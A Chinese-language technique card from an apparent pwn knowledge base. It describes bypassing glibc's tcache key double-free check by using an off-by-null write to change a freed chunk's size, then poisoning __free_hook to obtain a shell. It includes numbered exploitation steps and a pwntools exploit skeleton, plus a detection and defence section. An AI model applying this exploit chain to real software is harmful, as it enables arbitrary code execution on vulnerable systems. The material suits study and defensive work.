---
id: binary-pwn-heap-tcache-key-size-bin-scan-bypass
title: tcache key 校验的另一绕过：off-by-null 改已释放 chunk 的 size 使其二次 free 落入另一 bin，double-free 扫描遍历错链表
type: scenario
domain: binary
path: binary/pwn/heap
technique: tcache-key-check-size-swap-bin-bypass
tags:
- pwn
- heap
- tcache
- glibc
- double-free
- key
- off-by-null
- tcache-poisoning
- free-hook
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1179
  verified_at: '2026-12-13T18:26:20+08:00'
  notes: 已对照原文与3张图片核对：两0x110块布局、释放后tcachebins[0x110]两节点、null改B size为0x100后同块同挂[0x100]与[0x110]均与卡片一致；复核dedup：与既有key清零类卡绕过点不同(改已释放块size换bin使校验遍历错链表)，非重复；完整exp仅重写为骨架未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-tcache-key-size-bin-scan-bypass/
draft: false
kb_aliases:
- tcache key 绕过
- 改 size 换链表绕过 double free
- tcache double-free 绕过 key
- off-by-null 改 chunk size 二次释放
- tcache 双 bin double free
---

## 一句话结论

glibc 2.28+ 的 tcache 用 chunk 用户区 `+8` 的 `key` 字段识别 double-free，但校验只遍历"按当前 `size` 算出的那条 tcache 链表"：当程序没有改 `key` 的写原语、却有 off-by-null 能改到**已释放 chunk 的 size 字段**时，把该块 size 从 0x111 改成 0x100 再 `free` 一次，`key` 仍等于 `tcache` 但 `tc_idx` 变了，校验在新的空链表里找不到该块，于是它被压入第二个 size 的链表——同一个 chunk 同时存在于两条 tcache 链，形成 double-free，再走经典 tcache poisoning 打 `__free_hook` 即可 getshell。

## 原理

- **key 校验逻辑（glibc 2.28–2.33 系）**：`tcache_put` 把 chunk 挂入链表时写 `e->key = tcache`（tcache 结构体地址）。`_int_free` 的 tcache 路径先判断 `e->key == tcache`：不等则视为首次释放直接入链；相等则遍历 `tcache->entries[tc_idx]` 查找是否已存在同一地址，找到才报 `free(): double free detected in tcache 2`，找不到（概率性误报的巧合）则继续入链。
- **关键点：`tc_idx` 由 chunk 当前 `size` 计算**。`tc_idx = csize2tidx(chunksize(p))`，校验遍历的链表和 `tcache_put` 使用的链表都取自同一个新算出的 `tc_idx`。若两次 `free` 之间 chunk 的 `size` 被改掉，第二次 `free` 根本没去查"第一次 free 时它实际所在的那条链表"。
- **为什么能只改 size 不改 key**：`key` 在用户区 `+8`，`size` 在 chunk 头 `+8`（用户区前一个字段）。利用相邻前块（已重新分配）的 off-by-null 越界写，只能打到后一个已释放块的 `size` 最低字节，`key` 不被触碰、仍是 `tcache`。把 size 从 `0x111` 改成 `0x100` 同时清掉 `PREV_INUSE`，但 tcache 路径在 `tcache_put` 后直接 `return`，不做前后合并、也不校验下一个 chunk 的 size，因此该改动不会引发其它检查。
- **双重入链后的利用**：同一地址 B 同时挂在 `0x110` 与 `0x100` 两条链表。先从 `0x110` 链把 B 取出、借它写 `fd`/`key` 位把 `0x100` 链的 next 毒化成 `__free_hook`；再从 `0x100` 链两次取块：一次拿到 B 写 `/bin/sh`，一次拿到 `__free_hook` 并写入 `system`；最后 free 含 `/bin/sh` 的块即触发 `system("/bin/sh")`。
- **为什么成立**：double-free 防护依赖"地址 + 链表"的一致性，而 tcache 链表归属完全由可被溢出的 `size` 字段决定；程序只要存在"free 后不清指针/不清内容"以及一个能打到相邻块头的单字节写，防护即可被降级为普通的 tcache dup。
- **版本边界**：tcache 自 glibc 2.26 引入，key 机制自 2.28 生效；本手法针对的是 key 机制存在而 `__free_hook` 仍存在的版本（≤2.33）。2.32+ 的 safe-linking 会编码 tcache `fd`，双链表 double-free 仍能做成，但后续 poisoning 需要按 `目标 ^ (chunk>>12)` 编码。

## 触发条件

- 目标 glibc 启用 tcache 且带 key 校验（2.28+），并且仍存在 `__free_hook`/`__malloc_hook`（≤2.33）或其它可写的函数指针目标。
- 程序存在 double-free/UAF 语义（free 后不清指针即可重复 free），但**没有**直接写已释放 chunk 用户区（`key`）的编辑能力。
- 存在一个能写到相邻已释放块 `size` 字段最低字节的写原语（本例为 add 时 `buf[read(0, buf, size)] = 0` 的 off-by-null）。
- 两块的 size class 相邻，使被改后的 size 仍落在合法 tcache bin 范围（本例 0x110→0x100），且程序能分别发起命中两条链表的 `malloc` 请求（如 0x108 与 0xf8）。
- 攻击者对 libc 有泄漏或已知地址（本例程序直接打印 `system` 地址，据此回推 libc 基址）。

## 利用步骤

1. 申请两个同尺寸块 A、B（例：`add(0x108)` 两次，chunk size 0x110，用户区 0x108）。
2. 先 `free(B)` 再 `free(A)`，使 B 进入 0x110 tcache 链、A 在链头且 A 的用户区紧邻 B 的 `size` 字段。
3. 重新 `malloc(0x108)` 取回 A，写入恰好 0x108 字节数据，随后的 null 终止字节落在 B 的 `size` 最低字节：`0x111 → 0x100`。
4. 再次 `free(B)`：`key` 仍为 `tcache`，但 `tc_idx` 按 0x100 计算，遍历 0x100 链表找不到 B，于是 B 被压入 0x100 链；此时 B 同时在 0x100 与 0x110 两条链表中，double-free 成立。
5. 从 0x110 链取回 B，写入目标地址（如 `__free_hook`）两次，把 0x100 链的 next 毒化为该地址。
6. 从 0x100 链取块写入 `/bin/sh`，再取一块（此时返回 `__free_hook`）写入 `system`。
7. `free(/bin/sh 块)` 触发 `system("/bin/sh")`。

## PoC

原文给了完整 pwntools exp；下面为按步骤重写的最小骨架（菜单交互与 libc 版本相关偏移按目标调整，未在本机复跑）：

```python
# 前提：已泄漏 system 地址并算出 libc base（原文程序直接打印 &system）
free_hook = libc.sym["__free_hook"]

add(0x108, b"A" * 0x10)             # A, chunk size 0x110
add(0x108, b"B" * 0x10)             # B, 与 A 相邻
remove(1)                           # free B -> tcache[0x110]: B
remove(0)                           # free A -> tcache[0x110]: A -> B

add(0x108, b"D" * 0x108)            # 取回 A；末尾 '\x00' 把 B->size 0x111 改成 0x100
remove(1)                           # 二次 free B：key 校验遍历 0x100 链表（空）-> 通过，B 同时入 0x100 链

add(0x108, pack(free_hook) * 2)     # 从 0x110 链取回 B，毒化 0x100 链 next -> __free_hook
add(0xf8, b"/bin/sh\x00")           # 从 0x100 链取回 B，写命令串
add(0xf8, pack(system_addr))        # 0x100 链 next 指向 __free_hook，本次写入 system
remove(4)                           # free("/bin/sh") -> system("/bin/sh")
```

关键观察点（原文调试截图）：释放 A/B 后 `tcachebins[0x110]` 显示 `[0/2]`、`[1/2]` 两个节点；null 溢出并二次 free 后，同一块同时出现在 `tcachebins[0x100][0/1]` 与 `tcachebins[0x110][0/1]` 的地址上。

## 变体与关联

- 变体：改 size 的写原语可以是 off-by-null 以外的单字节/短写（越界写、UAF 编辑、单字节溢出），只要能把已释放块的 size 改到另一个合法 tcache bin；改大或改小取决于目标 bin 与后续请求。
- 变体：不想解 `__free_hook` 时可把二次取出的块毒化到 GOT（Full RELRO 下不可行）、栈（配 safe-linking 编码）或其它可写函数指针。
- 关联：[[binary-pwn-heap-glibc231-tcache-key-clear-repeated-free-freehook]]、[[binary-pwn-heap-glibc235-tcache-key-clear-stack-poison-rop]]、[[binary-pwn-heap-glibc243-tcache-key-bypass-got-system]] 走的是"写用户区把 key 清掉"路线；本卡在没有 key 写原语时改 size 换链表，绕过点不同。
- 关联：[[binary-pwn-heap-tcache-extend-self-size-overlap]] 是 free 前改**自身** size 造 chunk 重叠；本卡是改**已释放块** size 让二次 free 进另一条链，目标是 double-free 而非重叠。
- 边界：块必须在首次 free 后仍留在原 tcache 链中且 key 未被覆盖；size 必须是合法对齐值（低 3 位为 0）且落在 tcache 范围；程序若在 free 后清零指针/校验 size、或使用 hardened allocator，本手法失效。

## 检测与防御

- 检测：glibc 断言与错误信息（`free(): double free detected in tcache 2`、`malloc(): corrupted top size`、`free(): invalid size` 等）说明堆元数据已被篡改；不过本手法恰好绕过 double-free 断言，出现"无报错但 tcache bin 异常"时更需注意。
- 检测（利用侧取证）：调试器/内存快照中同一 chunk 地址同时出现在两个 size class 的 tcache 链；chunk `size` 字段与 `malloc` 请求不匹配；`__free_hook`/GOT 等写敏感地址在程序正常运行期间被改写。
- 防御：修复 off-by-null 与重复 free（free 后置空指针、写入长度严格限制）；编译器加固（`_FORTIFY_SOURCE`、ASan）；使用 Scudo/Hardened malloc 等安全分配器；升级到移除 `__free_hook` 的 glibc（2.34+）并保持 safe-linking 开启，可显著抬高后续利用成本。
